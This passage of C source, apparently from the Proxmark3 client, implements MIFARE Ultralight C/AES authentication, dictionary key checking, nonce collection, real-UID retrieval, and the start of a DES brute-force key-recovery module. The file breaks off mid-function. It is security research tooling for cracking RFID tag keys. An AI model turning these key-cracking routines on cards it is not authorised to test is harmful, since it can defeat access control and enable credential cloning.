    if ((retries > 0) && (ak_len == 0) && !skip_auth && available_pairs == 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is required for retries");
        return PM3_EINVARG;
    }
    if ((! check_answer) && (ak_len == 0)) {
        PrintAndLogEx(WARNING, "ERROR: Key is required for nocheck");
        return PM3_EINVARG;
    }
    if ((available_pairs > 0) && (ak_len > 0)) {
        PrintAndLogEx(WARNING, "ERROR: Key and pairs are mutually exclusive");
        return PM3_EINVARG;
    }

    if (skip_auth && !collect_nonces) {
        PrintAndLogEx(WARNING, "ERROR: noauth option only valid with collect option");
        return PM3_EINVARG;
    }

    uint64_t *nonces = NULL;
    if (collect_nonces) {
        nonces = calloc(1 + retries, sizeof(uint64_t));
        if (nonces == NULL) {
            PrintAndLogEx(WARNING, "Failed to allocate memory");
            return PM3_EMALLOC;
        }
    }

    // Swap endianness
    if (swap_endian && ak_len) {
        auth_key_ptr = SwapEndian64(authenticationkey, 16, 8);
    }

    int isok;
    uint32_t auths = 0;
    uint32_t ms = 0;

    // If no hex key is specified, try default keys
    if (ak_len == 0 && !collect_nonces && !skip_auth && available_pairs == 0) {

        PrintAndLogEx(INFO, "Called with no key, checking default keys...");
        isok = try_default_3des_keys(false, &auth_key_ptr, use_fastread0);
    } else {
        // try user-supplied

        do {
            uint16_t max_retries_per_call = retries;
            if (collect_nonces) {
                // Not strictly needed, but to avoid fw warning
                max_retries_per_call = ((g_conn.max_cmd_data_size - sizeof(uint32_t) * 2) / sizeof(uint64_t)) - 1;
            }
            isok = ul3pass_authentication(auth_key_ptr, MIFAREULC_KEY_INDEX, !keep_field_on, MIN(retries - auths, max_retries_per_call), &auths, &ms, false, !skip_auth, check_answer, use_fastread0, collect_nonces, (uint8_t *)(nonces + auths), reset_field, available_pairs, pairs);
        } while (skip_auth && auths < 1 + retries);
    }

    if (collect_nonces) {
        stat_ulc_nonces(auths, nonces);
    }

    if (!skip_auth) {
        if (isok == PM3_SUCCESS) {
            if (available_pairs > 0) {
                PrintAndLogEx(SUCCESS, "Authentication 3DES with nonce pair... " _GREEN_("ok"));
            } else {
                PrintAndLogEx(SUCCESS, "Authentication 3DES key... " _GREEN_("%s") " ( " _GREEN_("ok")" )", sprint_hex_inrow(auth_key_ptr, 16));
            }
        } else {
            PrintAndLogEx(WARNING, "Authentication ( " _RED_("fail") " )");
        }
    }
    if (retries > 0) {
        PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), (float)(ms / 1000.0));
        PrintAndLogEx(INFO, "Authentication attempts: %u", auths);
        PrintAndLogEx(INFO, "Speed: %.1f auths/s", (float)(auths * 1000.0 / ms));
    }
    free(nonces);
    return isok;
}

// Runs one dictionary against one key slot.  The device can only hold a few keys
// per frame, so the dictionary is fed to it in chunks: the first chunk selects the
// card, the last one drops the field.
static int mfu_auth_chk(uint8_t key_index, const char *filename, int fnlen, int segment,
                        int retries, uint8_t *ref_key, bool xor_ref_key, bool check_answer,
                        bool use_fastread0) {

    uint8_t *keyBlock = NULL;
    uint32_t keycnt = 0;
    int keysize = segment != -1 ? MIFAREU3P_KEY_SIZE / 4 : MIFAREU3P_KEY_SIZE;
    int ret = mfu_3pass_load_keys(&keyBlock, &keycnt, filename, fnlen, keysize);
    if (ret != PM3_SUCCESS) {
        return ret;
    }
    if (keycnt == 0) {
        PrintAndLogEx(ERR, "Dictionary contains no keys");
        free(keyBlock);
        return PM3_ESOFT;
    }

    // cap by what fits in one frame, then by what the nkeys field can announce
    uint32_t max_chunk = (g_conn.max_cmd_data_size - MIFAREU3P_CHKKEY_HEADER) / keysize;
    if (max_chunk > MIFAREU3P_CHKKEY_MAX_KEYS) {
        max_chunk = MIFAREU3P_CHKKEY_MAX_KEYS;
    }
    uint32_t chunksize = (keycnt > max_chunk) ? max_chunk : keycnt;

    // time
    uint32_t auths = 0;
    uint32_t ms = 0;

    // main keychunk loop
    for (int r = 0; r < retries + 1; r++) {

        // every pass needs its own select and its own teardown
        bool firstChunk = true, lastChunk = false;

        for (uint32_t i = 0; i < keycnt; i += chunksize) {

            if (kbd_enter_pressed()) {
                clearCommandBuffer();
                SendCommandNG(CMD_BREAK_LOOP, NULL, 0);
                SendCommandNG(CMD_FPGA_MAJOR_MODE_OFF, NULL, 0);   // field is still ON if not on last chunk
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(WARNING, "\naborted via keyboard!");
                goto out;
            }

            uint32_t nkeys = ((keycnt - i) > chunksize) ? chunksize : keycnt - i;

            // last chunk?
            if (nkeys == keycnt - i) {
                lastChunk = true;
            }

            int res = mfu_3pass_check_keys(key_index, firstChunk, lastChunk, nkeys, segment, ref_key, xor_ref_key, keyBlock + (i * keysize), false, true, &auths, &ms, check_answer, use_fastread0);
            firstChunk = false;

            // all keys
            if (res == PM3_SUCCESS) {
                PrintAndLogEx(NORMAL, "");
                goto out;
            }

            // aborted or no answer,  the field is still ON if not on last chunk
            if ((res == PM3_EOPABORTED) || (res == PM3_ETIMEOUT)) {
                clearCommandBuffer();
                SendCommandNG(CMD_FPGA_MAJOR_MODE_OFF, NULL, 0);
                if (res == PM3_ETIMEOUT) {
                    ret = res;
                }
                PrintAndLogEx(NORMAL, "");
                goto out;
            }
            PrintAndLogEx(INPLACE, "Testing %5u/%5u ( " _YELLOW_("%02.1f") "%% )", i + nkeys, keycnt, (float)(i + nkeys) * 100 / keycnt);
        } // end chunks of keys
    }
    PrintAndLogEx(NORMAL, "");
out:
    PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), (float)(ms / 1000.0));
    PrintAndLogEx(INFO, "Authentication attempts: %u", auths);
    // ms is 0 until a chunk answers
    if (ms) {
        PrintAndLogEx(INFO, "Speed: %.1f auths/s", (float)(auths * 1000.0 / ms));
    }

    free(keyBlock);
    PrintAndLogEx(NORMAL, "");
    return ret;
}

static int CmdHF14AMfUAuthChk(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu chk",
                  "Checks MIFARE Ultralight C / Ultralight AES tag keys against a dictionary file.\n"
                  "The tag type is read off the card and picks the key slot to attack.\n"
                  "  UL-C ..... single 3DES key, --idx does not apply\n"
                  "  UL-AES ... key index 0 DataProtKey ( default )\n"
                  "             key index 1 UIDRetrKey\n"
                  "             key index 2 OriginalityKey\n"
                  "Without -f, " _YELLOW_(MFU_DEFAULT_KEY_DIC) " is used for both tag types.\n"
                  "A segment check ( -s ) holds 4 byte keys, so it needs its own dictionary via -f.",
                  "hf mfu chk\n"
                  "hf mfu chk -f mfulc_default_keys.dic\n"
                  "hf mfu chk -f mfulaes_hw1.dic --idx 1\n"
                  "hf mfu chk -f mfulc_segment_hw1.dic -s 0");

    void *argtable[] = {
        arg_param_begin,
        arg_str0("f", "file", "<fn>", "filename of dictionary"),
        arg_int0("i", "idx", "<0..2>", "Key index, Ultralight AES only ( def: 0 )"),
        arg_int0("s", "segment", "<0..3>", "Segment index ( full key if not specified )"),
        arg_int0("r", "retries", "<0..255>", "Number of retries ( def: 0 )"),
        arg_str0("k", "key", "<hex>", "Starting key, 16 hex bytes ( def: zero key ), for segment check"),
        arg_lit0("x", "xor", "XOR starting key with segment candidates ( def: override )"),
        arg_lit0("n", "nocheck", "Skip checking tag answer correctness"),
        arg_lit0("0", "read0", "Use fast READ0 ( skip anticol )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int fnlen = 0;
    char filename[FILE_PATH_SIZE] = {0};
    CLIParamStrToBuf(arg_get_str(ctx, 1), (uint8_t *)filename, FILE_PATH_SIZE, &fnlen);
    int key_idx = arg_get_int_def(ctx, 2, -1);   // -1 means not given
    int segment = arg_get_int_def(ctx, 3, -1);   // -1 means full key
    int retries = arg_get_int_def(ctx, 4, 0);
    int ref_keylen = 0;
    uint8_t ref_key[16] = {0};
    CLIGetHexWithReturn(ctx, 5, ref_key, &ref_keylen);
    bool xor_ref_key = arg_get_lit(ctx, 6);
    bool check_answer = !arg_get_lit(ctx, 7);
    bool use_fastread0 = arg_get_lit(ctx, 8);
    CLIParserFree(ctx);

    if (key_idx < -1 || key_idx > 2) {
        PrintAndLogEx(ERR, "Invalid key index ( must be 0..2 )");
        return PM3_EINVARG;
    }
    if (segment < -1 || segment > 3) {
        PrintAndLogEx(ERR, "Invalid segment ( must be 0..3 )");
        return PM3_EINVARG;
    }
    if (retries < 0 || retries > 255) {
        PrintAndLogEx(ERR, "Invalid retries ( must be 0..255 )");
        return PM3_EINVARG;
    }
    if (ref_keylen && ref_keylen != MIFAREU3P_KEY_SIZE) {
        PrintAndLogEx(WARNING, "Key must be %i hex bytes. Got %d", MIFAREU3P_KEY_SIZE, ref_keylen);
        return PM3_EINVARG;
    }

    if (fnlen == 0) {
        if (segment != -1) {
            PrintAndLogEx(ERR, "A segment check needs a segment dictionary, pass one with " _YELLOW_("-f"));
            PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("mfulc_segment_hw1.dic") "` or `" _YELLOW_("mfulaes_segment_hw1.dic") "`");
            return PM3_EFILE;
        }
        fnlen = snprintf(filename, sizeof(filename), MFU_DEFAULT_KEY_DIC);
        PrintAndLogEx(INFO, "No dictionary given, using " _YELLOW_("%s"), filename);
    }

    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        PrintAndLogEx(WARNING, "No Ultralight tag found");
        return PM3_ESOFT;
    }
    ul_print_type(tagtype, 0);

    uint8_t key_index;
    if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
        key_index = (key_idx == -1) ? 0 : (uint8_t)key_idx;
    } else if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
        if (key_idx != -1) {
            PrintAndLogEx(ERR, "Ultralight C holds a single key, " _YELLOW_("--idx") " is for Ultralight AES");
            return PM3_EINVARG;
        }
        key_index = MIFAREULC_KEY_INDEX;
    } else {
        PrintAndLogEx(ERR, "Tag is neither Ultralight C nor Ultralight AES");
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu info") "` to see what this tag is");
        return PM3_EINVARG;
    }

    return mfu_auth_chk(key_index, filename, fnlen, segment, retries, ref_key, xor_ref_key, check_answer, use_fastread0);
}
//-------------------------------------------------------------------------------
// Ultralight AES Methods
//-------------------------------------------------------------------------------

// Ultralight AES Authentication
//
static int CmdHF14AMfUAESAuth(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu aesauth",
                  "Tests AES key on Mifare Ultralight AES tags.\n"
                  "If no key is specified, null key will be tried.\n"
                  "  Key index 0... DataProtKey ( default )\n"
                  "  Key index 1... UIDRetrKey\n"
                  "  Key index 2... OriginalityKey\n",
                  "hf mfu aesauth\n"
                  "hf mfu aesauth --key <16 hex bytes> --idx <0..2>\n"
                  "hf mfu aesauth --key <16 hex bytes> --idx <0..2> --schann"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0(NULL, "key", "<hex>",   "AES key ( 16 hex bytes )"),
        arg_int0("i", "idx", "<0..2>", "Key index ( def: 0 )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0("k", NULL, "Keep field on ( only if a key is provided )"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_int0("r", "retries", "<n>", "Number of retries ( def: 0 )"),
        arg_lit0("n", "nocheck", "Skip checking tag answer correctness"),
        arg_lit0("0", "read0", "Use fast READ0 ( skip anticol )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authentication_key[16] = {0};
    uint8_t *auth_key_ptr = authentication_key;
    CLIGetHexWithReturn(ctx, 1, authentication_key, &ak_len);
    int key_index = arg_get_int_def(ctx, 2, 0);
    bool swap_endian = arg_get_lit(ctx, 3);
    bool keep_field_on = arg_get_lit(ctx, 4);
    bool use_schann = arg_get_lit(ctx, 5);
    int retries = arg_get_int_def(ctx, 6, 0);
    bool check_answer = !arg_get_lit(ctx, 7);
    bool use_fastread0 = arg_get_lit(ctx, 8);
    CLIParserFree(ctx);

    if (ak_len == 0) {
        // default to null key
        ak_len = 16;
    }
    if (ak_len != 16) {
        PrintAndLogEx(WARNING, "Invalid key length");
        return PM3_EINVARG;
    }

    if (key_index < 0 || key_index > 2) {
        PrintAndLogEx(WARNING, "Invalid key index");
        return PM3_EINVARG;
    }

    // Swap endianness
    if (swap_endian && ak_len) {
        auth_key_ptr = SwapEndian64(authentication_key, ak_len, 16);
    }

    if (retries < 0 || retries > 10000) {
        PrintAndLogEx(ERR, "Invalid retries ( must be 0..10000 )");
        return PM3_EINVARG;
    }
    uint32_t auths = 0;
    uint32_t ms = 0;

    int result = ul3pass_authentication(auth_key_ptr, key_index, !keep_field_on, retries, &auths, &ms, use_schann, true, check_answer, use_fastread0, false, NULL, false, 0, NULL);
    if (result == PM3_SUCCESS) {
        PrintAndLogEx(SUCCESS, "Authentication with " _YELLOW_("%s") " " _GREEN_("%s") " ( " _GREEN_("ok")" )"
                      , key_type[key_index]
                      , sprint_hex_inrow(auth_key_ptr, ak_len)
                     );
    } else {
        PrintAndLogEx(WARNING, "Authentication with " _YELLOW_("%s") " ( " _RED_("fail") " )", key_type[key_index]);
    }
    if (retries > 0) {
        PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), (float)(ms / 1000.0));
        PrintAndLogEx(INFO, "Authentication attempts: %u", auths);
        PrintAndLogEx(INFO, "Speed: %.1f auths/s", (float)(auths * 1000.0 / ms));
    }
    return result;
}




static int CmdHF14AMfUAESGetUID(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu aesgetuid",
                  "Retreives real UID on Mifare Ultralight AES tags when random ID is enabled.\n"
                  "Uses key index 1 ( UIDRetrKey ).\n"
                  "If no key is specified, null key will be tried.\n",
                  "hf mfu aesgetuid\n"
                  "hf mfu aesgetuid --key <16 hex bytes>\n"
                  "hf mfu aesgetuid --key <16 hex bytes> --schann"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0(NULL, "key", "<hex>",   "AES key ( 16 hex bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_int0("r", "retries", "<n>", "Number of retries ( def: 0 )"),
        arg_lit0("n", "nocheck", "Skip checking tag answer correctness"),
        arg_lit0("0", "read0", "Use fast READ0 ( skip anticol )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authentication_key[16] = {0};
    uint8_t *auth_key_ptr = authentication_key;
    CLIGetHexWithReturn(ctx, 1, authentication_key, &ak_len);
    int key_index = 1;
    bool swap_endian = arg_get_lit(ctx, 2);
    bool keep_field_on = true;
    bool use_schann = arg_get_lit(ctx, 3);
    int retries = arg_get_int_def(ctx, 4, 0);
    bool check_answer = !arg_get_lit(ctx, 5);
    bool use_fastread0 = arg_get_lit(ctx, 6);
    CLIParserFree(ctx);

    if (ak_len == 0) {
        // default to null key
        ak_len = 16;
    }
    if (ak_len != 16) {
        PrintAndLogEx(WARNING, "Invalid key length");
        return PM3_EINVARG;
    }

    if (key_index < 0 || key_index > 2) {
        PrintAndLogEx(WARNING, "Invalid key index");
        return PM3_EINVARG;
    }

    // Swap endianness
    if (swap_endian && ak_len) {
        auth_key_ptr = SwapEndian64(authentication_key, ak_len, 16);
    }

    if (retries < 0 || retries > 10000) {
        PrintAndLogEx(ERR, "Invalid retries ( must be 0..10000 )");
        return PM3_EINVARG;
    }
    uint32_t auths = 0;
    uint32_t ms = 0;

    int result = ul3pass_authentication(auth_key_ptr, key_index, !keep_field_on, retries, &auths, &ms, use_schann, true, check_answer, use_fastread0, false, NULL, false, 0, NULL);
    if (result == PM3_SUCCESS) {
        PrintAndLogEx(SUCCESS, "Authentication with " _YELLOW_("%s") " " _GREEN_("%s") " ( " _GREEN_("ok")" )"
                      , key_type[key_index]
                      , sprint_hex_inrow(auth_key_ptr, ak_len)
                     );
    } else {
        PrintAndLogEx(WARNING, "Authentication with " _YELLOW_("%s") " ( " _RED_("fail") " )", key_type[key_index]);
        return PM3_ESOFT;
    }
    if (retries > 0) {
        PrintAndLogEx(INFO, "Time spent " _YELLOW_("%.1fs"), (float)(ms / 1000.0));
        PrintAndLogEx(INFO, "Authentication attempts: %u", auths);
        PrintAndLogEx(INFO, "Speed: %.1f auths/s", (float)(auths * 1000.0 / ms));
    }

    uint8_t data[8] = {0x00};
    int status = ul_read(0, data, sizeof(data), use_schann);
    if (status <= 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didn't answer to READ %i", status);
        return PM3_ESOFT;
    }
    uint8_t uid[7] = {data[0], data[1], data[2], data[4], data[5], data[6], data[7]};
    PrintAndLogEx(SUCCESS, "UID: " _GREEN_("%s"), sprint_hex(uid, 7));

    return PM3_SUCCESS;
}

//DESBRUTE Translation: C2Pwn

typedef enum {
    MFULC_DESBRUTE_LFSR_UNDEF = 0,
    MFULC_DESBRUTE_LFSR_ULCG = 1,
    MFULC_DESBRUTE_LFSR_MFC = 2,
} mfulc_desbrute_lfsr_t;

typedef struct {
    uint32_t start;
    uint32_t end;
    int key_mode;
    bool candidate_in_k1;
    int var_offset;
    uint8_t init_ciphertext[8];
    uint8_t prev_ciphertext[8];
    uint8_t ciphertext[8];
    uint64_t init_ip_block;
    uint64_t prev_ciphertext_be;
    uint64_t ciphertext_ip_block;
    uint8_t base_key[16];
    uint64_t fixed_sk[16];
    uint64_t cand_sk_base[16];
    uint64_t cand_sk_contrib[28 * 16];
    mfulc_desbrute_lfsr_t lfsr_type;
    bool is_reader_mode;
    int thread_id;
} mfulc_desbrute_thread_args_t;

typedef struct {
    volatile bool found;
    volatile bool aborted;
    uint32_t found_idx;
    uint8_t found_key[16];
} mfulc_desbrute_shared_t;

typedef struct {
    mfulc_desbrute_thread_args_t args;
    mfulc_desbrute_shared_t *shared;
    volatile uint32_t progress;
    volatile bool done;
} mfulc_desbrute_worker_args_t;

static uint64_t mfulc_desbrute_be64(const uint8_t *b) {
    return ((uint64_t)b[0] << 56) | ((uint64_t)b[1] << 48) |
           ((uint64_t)b[2] << 40) | ((uint64_t)b[3] << 32) |
           ((uint64_t)b[4] << 24) | ((uint64_t)b[5] << 16) |
           ((uint64_t)b[6] << 8) | (uint64_t)b[7];
}

static const uint8_t MFULC_DES_PC1[56] = {
    57, 49, 41, 33, 25, 17, 9, 1, 58, 50, 42, 34, 26, 18,
    10, 2, 59, 51, 43, 35, 27, 19, 11, 3, 60, 52, 44, 36,
    63, 55, 47, 39, 31, 23, 15, 7, 62, 54, 46, 38, 30, 22,
    14, 6, 61, 53, 45, 37, 29, 21, 13, 5, 28, 20, 12, 4
};

static const uint8_t MFULC_DES_PC2[48] = {
    14, 17, 11, 24, 1, 5, 3, 28, 15, 6, 21, 10,
    23, 19, 12, 4, 26, 8, 16, 7, 27, 20, 13, 2,
    41, 52, 31, 37, 47, 55, 30, 40, 51, 45, 33, 48,
    44, 49, 39, 56, 34, 53, 46, 42, 50, 36, 29, 32
};

static const uint8_t MFULC_DES_SHIFTS[16] = {
    1, 1, 2, 2, 2, 2, 2, 2, 1, 2, 2, 2, 2, 2, 2, 1
};

static const uint8_t MFULC_DES_IP[64] = {
    58, 50, 42, 34, 26, 18, 10, 2, 60, 52, 44, 36, 28, 20, 12, 4,
    62, 54, 46, 38, 30, 22, 14, 6, 64, 56, 48, 40, 32, 24, 16, 8,
    57, 49, 41, 33, 25, 17, 9, 1, 59, 51, 43, 35, 27, 19, 11, 3,
    61, 53, 45, 37, 29, 21, 13, 5, 63, 55, 47, 39, 31, 23, 15, 7
};

static const uint8_t MFULC_DES_FP[64] = {
    40, 8, 48, 16, 56, 24, 64, 32, 39, 7, 47, 15, 55, 23, 63, 31,
    38, 6, 46, 14, 54, 22, 62, 30, 37, 5, 45, 13, 53, 21, 61, 29,
    36, 4, 44, 12, 52, 20, 60, 28, 35, 3, 43, 11, 51, 19, 59, 27,
    34, 2, 42, 10, 50, 18, 58, 26, 33, 1, 41, 9, 49, 17, 57, 25
};

static const uint32_t MFULC_DES_SP[512] = {
    0x00808200, 0x00000000, 0x00008000, 0x00808202, 0x00808002, 0x00008202, 0x00000002, 0x00008000, 0x00000200, 0x00808200, 0x00808202, 0x00000200, 0x00800202, 0x00808002, 0x00800000, 0x00000002, 0x00000202, 0x00800200, 0x00800200, 0x00008200, 0x00008200, 0x00808000, 0x00808000, 0x00800202, 0x00008002, 0x00800002, 0x00800002, 0x00008002, 0x00000000, 0x00000202, 0x00008202, 0x00800000, 0x00008000, 0x00808202, 0x00000002, 0x00808000, 0x00808200, 0x00800000, 0x00800000, 0x00000200, 0x00808002, 0x00008000, 0x00008200, 0x00800002, 0x00000200, 0x00000002, 0x00800202, 0x00008202, 0x00808202, 0x00008002, 0x00808000, 0x00800202, 0x00800002, 0x00000202, 0x00008202, 0x00808200, 0x00000202, 0x00800200, 0x00800200, 0x00000000, 0x00008002, 0x00008200, 0x00000000, 0x00808002,
    0x40084010, 0x40004000, 0x00004000, 0x00084010, 0x00080000, 0x00000010, 0x40080010, 0x40004010, 0x40000010, 0x40084010, 0x40084000, 0x40000000, 0x40004000, 0x00080000, 0x00000010, 0x40080010, 0x00084000, 0x00080010, 0x40004010, 0x00000000, 0x40000000, 0x00004000, 0x00084010, 0x40080000, 0x00080010, 0x40000010, 0x00000000, 0x00084000, 0x00004010, 0x40084000, 0x40080000, 0x00004010, 0x00000000, 0x00084010, 0x40080010, 0x00080000, 0x40004010, 0x40080000, 0x40084000, 0x00004000, 0x40080000, 0x40004000, 0x00000010, 0x40084010, 0x00084010, 0x00000010, 0x00004000, 0x40000000, 0x00004010, 0x40084000, 0x00080000, 0x40000010, 0x00080010, 0x40004010, 0x40000010, 0x00080010, 0x00084000, 0x00000000, 0x40004000, 0x00004010, 0x40000000, 0x40080010, 0x40084010, 0x00084000,
    0x00000104, 0x04010100, 0x00000000, 0x04010004, 0x04000100, 0x00000000, 0x00010104, 0x04000100, 0x00010004, 0x04000004, 0x04000004, 0x00010000, 0x04010104, 0x00010004, 0x04010000, 0x00000104, 0x04000000, 0x00000004, 0x04010100, 0x00000100, 0x00010100, 0x04010000, 0x04010004, 0x00010104, 0x04000104, 0x00010100, 0x00010000, 0x04000104, 0x00000004, 0x04010104, 0x00000100, 0x04000000, 0x04010100, 0x04000000, 0x00010004, 0x00000104, 0x00010000, 0x04010100, 0x04000100, 0x00000000, 0x00000100, 0x00010004, 0x04010104, 0x04000100, 0x04000004, 0x00000100, 0x00000000, 0x04010004, 0x04000104, 0x00010000, 0x04000000, 0x04010104, 0x00000004, 0x00010104, 0x00010100, 0x04000004, 0x04010000, 0x04000104, 0x00000104, 0x04010000, 0x00010104, 0x00000004, 0x04010004, 0x00010100,
    0x80401000, 0x80001040, 0x80001040, 0x00000040, 0x00401040, 0x80400040, 0x80400000, 0x80001000, 0x00000000, 0x00401000, 0x00401000, 0x80401040, 0x80000040, 0x00000000, 0x00400040, 0x80400000, 0x80000000, 0x00001000, 0x00400000, 0x80401000, 0x00000040, 0x00400000, 0x80001000, 0x00001040, 0x80400040, 0x80000000, 0x00001040, 0x00400040, 0x00001000, 0x00401040, 0x80401040, 0x80000040, 0x00400040, 0x80400000, 0x00401000, 0x80401040, 0x80000040, 0x00000000, 0x00000000, 0x00401000, 0x00001040, 0x00400040, 0x80400040, 0x80000000, 0x80401000, 0x80001040, 0x80001040, 0x00000040, 0x80401040, 0x80000040, 0x80000000, 0x00001000, 0x80400000, 0x80001000, 0x00401040, 0x80400040, 0x80001000, 0x00001040, 0x00400000, 0x80401000, 0x00000040, 0x00400000, 0x00001000, 0x00401040,
    0x00000080, 0x01040080, 0x01040000, 0x21000080, 0x00040000, 0x00000080, 0x20000000, 0x01040000, 0x20040080, 0x00040000, 0x01000080, 0x20040080, 0x21000080, 0x21040000, 0x00040080, 0x20000000, 0x01000000, 0x20040000, 0x20040000, 0x00000000, 0x20000080, 0x21040080, 0x21040080, 0x01000080, 0x21040000, 0x20000080, 0x00000000, 0x21000000, 0x01040080, 0x01000000, 0x21000000, 0x00040080, 0x00040000, 0x21000080, 0x00000080, 0x01000000, 0x20000000, 0x01040000, 0x21000080, 0x20040080, 0x01000080, 0x20000000, 0x21040000, 0x01040080, 0x20040080, 0x00000080, 0x01000000, 0x21040000, 0x21040080, 0x00040080, 0x21000000, 0x21040080, 0x01040000, 0x00000000, 0x20040000, 0x21000000, 0x00040080, 0x01000080, 0x20000080, 0x00040000, 0x00000000, 0x20040000, 0x01040080, 0x20000080,
    0x10000008, 0x10200000, 0x00002000, 0x10202008, 0x10200000, 0x00000008, 0x10202008, 0x00200000, 0x10002000, 0x00202008, 0x00200000, 0x10000008, 0x00200008, 0x10002000, 0x10000000, 0x00002008, 0x00000000, 0x00200008, 0x10002008, 0x00002000, 0x00202000, 0x10002008, 0x00000008, 0x10200008, 0x10200008, 0x00000000, 0x00202008, 0x10202000, 0x00002008, 0x00202000, 0x10202000, 0x10000000, 0x10002000, 0x00000008, 0x10200008, 0x00202000, 0x10202008, 0x00200000, 0x00002008, 0x10000008, 0x00200000, 0x10002000, 0x10000000, 0x00002008, 0x10000008, 0x10202008, 0x00202000, 0x10200000, 0x00202008, 0x10202000, 0x00000000, 0x10200008, 0x00000008, 0x00002000, 0x10200000, 0x00202008, 0x00002000, 0x00200008, 0x10002008, 0x00000000, 0x10202000, 0x10000000, 0x00200008, 0x10002008,
    0x00100000, 0x02100001, 0x02000401, 0x00000000, 0x00000400, 0x02000401, 0x00100401, 0x02100400, 0x02100401, 0x00100000, 0x00000000, 0x02000001, 0x00000001, 0x02000000, 0x02100001, 0x00000401, 0x02000400, 0x00100401, 0x00100001, 0x02000400, 0x02000001, 0x02100000, 0x02100400, 0x00100001, 0x02100000, 0x00000400, 0x00000401, 0x02100401, 0x00100400, 0x00000001, 0x02000000, 0x00100400, 0x02000000, 0x00100400, 0x00100000, 0x02000401, 0x02000401, 0x02100001, 0x02100001, 0x00000001, 0x00100001, 0x02000000, 0x02000400, 0x00100000, 0x02100400, 0x00000401, 0x00100401, 0x02100400, 0x00000401, 0x02000001, 0x02100401, 0x02100000, 0x00100400, 0x00000000, 0x00000001, 0x02100401, 0x00000000, 0x00100401, 0x02100000, 0x00000400, 0x02000001, 0x02000400, 0x00000400, 0x00100001,
    0x08000820, 0x00000800, 0x00020000, 0x08020820, 0x08000000, 0x08000820, 0x00000020, 0x08000000, 0x00020020, 0x08020000, 0x08020820, 0x00020800, 0x08020800, 0x00020820, 0x00000800, 0x00000020, 0x08020000, 0x08000020, 0x08000800, 0x00000820, 0x00020800, 0x00020020, 0x08020020, 0x08020800, 0x00000820, 0x00000000, 0x00000000, 0x08020020, 0x08000020, 0x08000800, 0x00020820, 0x00020000, 0x00020820, 0x00020000, 0x08020800, 0x00000800, 0x00000020, 0x08020020, 0x00000800, 0x00020820, 0x08000800, 0x00000020, 0x08000020, 0x08020000, 0x08020020, 0x08000000, 0x00020000, 0x08000820, 0x00000000, 0x08020820, 0x00020020, 0x08000020, 0x08020000, 0x08000800, 0x08000820, 0x00000000, 0x08020820, 0x00020800, 0x00020800, 0x00000820, 0x00000820, 0x00020020, 0x08000000, 0x08020800
};

static uint64_t mfulc_desbrute_perm(uint64_t src, int src_bits, const uint8_t *tbl, int n) {
    uint64_t dst = 0;
    for (int i = 0; i < n; i++) {
        int sb = tbl[i] - 1;
        dst |= ((src >> (src_bits - 1 - sb)) & 1ULL) << (n - 1 - i);
    }
    return dst;
}

static void mfulc_desbrute_keyschedule(uint64_t key64, uint64_t sk[16]) {
    uint64_t key56 = mfulc_desbrute_perm(key64, 64, MFULC_DES_PC1, 56);
    uint32_t c = (uint32_t)(key56 >> 28) & 0x0FFFFFFF;
    uint32_t d = (uint32_t)key56 & 0x0FFFFFFF;

    for (int i = 0; i < 16; i++) {
        int s = MFULC_DES_SHIFTS[i];
        c = ((c << s) | (c >> (28 - s))) & 0x0FFFFFFF;
        d = ((d << s) | (d >> (28 - s))) & 0x0FFFFFFF;
        sk[i] = mfulc_desbrute_perm(((uint64_t)c << 28) | d, 56, MFULC_DES_PC2, 48);
    }
}

static uint32_t mfulc_desbrute_f(uint32_t r, uint64_t k) {
    uint32_t r0 = ((r & 1u) << 5) | ((r >> 27) & 0x1Fu);
    uint32_t r1 = (r >> 23) & 0x3Fu;
    uint32_t r2 = (r >> 19) & 0x3Fu;
    uint32_t r3 = (r >> 15) & 0x3Fu;
    uint32_t r4 = (r >> 11) & 0x3Fu;
    uint32_t r5 = (r >> 7) & 0x3Fu;
    uint32_t r6 = (r >> 3) & 0x3Fu;
    uint32_t r7 = ((r & 0x1Fu) << 1) | ((r >> 31) & 1u);

    r0 ^= (uint32_t)((k >> 42) & 0x3Fu);
    r1 ^= (uint32_t)((k >> 36) & 0x3Fu);
    r2 ^= (uint32_t)((k >> 30) & 0x3Fu);
    r3 ^= (uint32_t)((k >> 24) & 0x3Fu);
    r4 ^= (uint32_t)((k >> 18) & 0x3Fu);
    r5 ^= (uint32_t)((k >> 12) & 0x3Fu);
    r6 ^= (uint32_t)((k >> 6) & 0x3Fu);
    r7 ^= (uint32_t)(k & 0x3Fu);

    return MFULC_DES_SP[r0] ^ MFULC_DES_SP[64 + r1] ^ MFULC_DES_SP[128 + r2] ^ MFULC_DES_SP[192 + r3] ^
           MFULC_DES_SP[256 + r4] ^ MFULC_DES_SP[320 + r5] ^ MFULC_DES_SP[384 + r6] ^ MFULC_DES_SP[448 + r7];
}

static uint64_t mfulc_desbrute_des_rounds(uint64_t ip_block, const uint64_t sk[16], bool decrypt) {
    uint32_t l = (uint32_t)(ip_block >> 32);
